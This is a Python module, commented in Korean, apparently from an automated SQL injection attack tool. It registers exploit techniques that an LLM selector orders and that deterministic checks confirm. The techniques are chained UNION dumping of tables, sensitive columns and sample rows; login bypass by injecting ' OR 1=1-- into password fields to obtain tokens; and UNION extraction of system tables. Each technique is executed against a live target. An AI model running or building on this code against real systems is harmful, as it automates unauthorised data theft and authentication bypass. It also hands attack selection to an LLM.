"""기법 레지스트리 (하이브리드 접근 — 실험).

지금까지 하드코딩/분산돼 있던 '익스플로잇 기법'들을 선언형 레지스트리로 모은다.
각 기법은 {적용 조건, 시도(실측·결정론 검증)}를 갖는다. LLM 선택기(selector)는
'어떤 기법을 어떤 순서로' 고르기만 하고, **성공 판정은 각 기법 내부의 결정론 검증**이
담당한다(환각·오탐 차단). 새 기법 추가 = 레지스트리에 항목 하나.

핵심 불변식: LLM 은 '무엇을 시도할지'만 제안, '성공했는지'는 결정론이 정한다.
"""

from __future__ import annotations

from dataclasses import dataclass, field
from typing import Any, Callable

from ..core.finding import VULN_SQLI, Finding
from ..verify.exploit import (
    UnionExploitBuilder, attach_auth_bypass, detect_db_engine,
)


@dataclass
class TechniqueResult:
    """기법 1회 시도 결과 (결정론 검증 포함)."""

    technique: str
    success: bool
    summary: str = ""
    poc: dict = field(default_factory=dict)   # complete_poc / grounded_exploit 형태


@dataclass
class Technique:
    """하나의 익스플로잇 기법.

    applies(finding) → 이 기법이 적용 가능한 상황인가(결정론 게이트).
    attempt(finding, session, delay) → 실제 타깃에 시도하고 결정론으로 성공 판정.
    """

    name: str
    vuln_type: str
    description: str
    applies: Callable[[Finding], bool]
    attempt: Callable[..., TechniqueResult]


# --- 구체 기법들 (기존 exploit.py 재사용, 성공 판정은 결정론) ------------------

def _is_login(f: Finding) -> bool:
    body = f.location.get("body_template") or {}
    return (f.location.get("kind") == "json_body"
            and any(k.lower() in ("password", "passwd", "pwd", "pass") for k in body))


def _union_applies(f: Finding) -> bool:
    # UNION 추출은 '데이터 반영형'에 쓴다. 로그인류(비번 필드)는 응답이 데이터 미반영 →
    # 인증 우회가 적합하므로 union 기법 대상에서 제외.
    return (f.vuln_type == VULN_SQLI
            and f.location.get("kind", "query") in ("query", "json_body")
            and not _is_login(f))


def _union_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    from ..detectors.base import InjectionTarget
    loc = f.location
    tgt = InjectionTarget(url=loc.get("url", ""), param=loc.get("param", ""),
                          method=loc.get("method", "GET"),
                          kind=loc.get("kind", "query"),
                          body_template=loc.get("body_template"))
    ex = UnionExploitBuilder(delay=delay).build(session, tgt, detect_db_engine(f))
    if ex.confirmed:
        return TechniqueResult("union_extract", True, ex.summary(),
                               {"type": "union", "context": ex.context,
                                "columns": ex.column_count, "extracted": ex.extracted,
                                "payloads": ex.payloads})
    return TechniqueResult("union_extract", False, "UNION 반영/추출 실패")


def _authbypass_applies(f: Finding) -> bool:
    body = f.location.get("body_template") or {}
    return (f.vuln_type == VULN_SQLI and f.location.get("kind") == "json_body"
            and any(k.lower() in ("password", "passwd", "pwd", "pass") for k in body))


def _authbypass_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    pl = attach_auth_bypass(f, delay=delay)
    if pl:
        return TechniqueResult("auth_bypass", True, f"인증 우회 성공: {pl!r}",
                               f.evidence.detail.get("complete_poc", {}))
    return TechniqueResult("auth_bypass", False, "인증 우회 실패")


def _uniondump_attempt(f: Finding, session=None, delay: float = 0.0) -> TechniqueResult:
    """체이닝 기법: 테이블 목록 → 민감 테이블의 컬럼 → 표본 행까지 실측."""
    from ..detectors.base import InjectionTarget
    loc = f.location
    tgt = InjectionTarget(url=loc.get("url", ""), param=loc.get("param", ""),
                          method=loc.get("method", "GET"),
                          kind=loc.get("kind", "query"),
                          body_template=loc.get("body_template"))
    res = UnionExploitBuilder(delay=delay).dump_table(session, tgt, detect_db_engine(f))
    if res and res.get("tables"):
        poc = {"type": "union_dump", "tables": res.get("tables"),
               "table": res.get("table"), "columns": res.get("columns"),
               "sampled_column": res.get("sampled_column"), "sample": res.get("sample")}
        return TechniqueResult(
            "union_dump", True,
            f"테이블 '{res.get('table')}' 컬럼·표본행까지 체인 덤프", poc)
    return TechniqueResult("union_dump", False, "체인 추출 실패")


DEFAULT_TECHNIQUES: list[Technique] = [
    Technique("union_dump", VULN_SQLI,
              "UNION 체이닝: 테이블→민감 테이블의 컬럼→표본 행까지 단계적으로 추출",
              _union_applies, _uniondump_attempt),
    Technique("auth_bypass", VULN_SQLI,
              "로그인류 SQLi: 자격증명 필드에 ' OR 1=1-- 주입해 인증 우회(토큰 발급)",
              _authbypass_applies, _authbypass_attempt),
    Technique("union_extract", VULN_SQLI,
              "UNION SELECT 로 컬럼 수 맞춰 시스템 테이블/데이터 추출(응답 반영 필요)",
              _union_applies, _union_attempt),
]


class TechniqueRegistry:
    def __init__(self, techniques: list[Technique] | None = None) -> None:
        self.techniques = list(techniques if techniques is not None else DEFAULT_TECHNIQUES)

    def register(self, t: Technique) -> None:
        self.techniques.append(t)

    def applicable(self, finding: Finding) -> list[Technique]:
        """적용 가능한 기법만(결정론 게이트)."""
        return [t for t in self.techniques if t.applies(finding)]

    def by_name(self, name: str) -> Technique | None:
        return next((t for t in self.techniques if t.name == name), None)
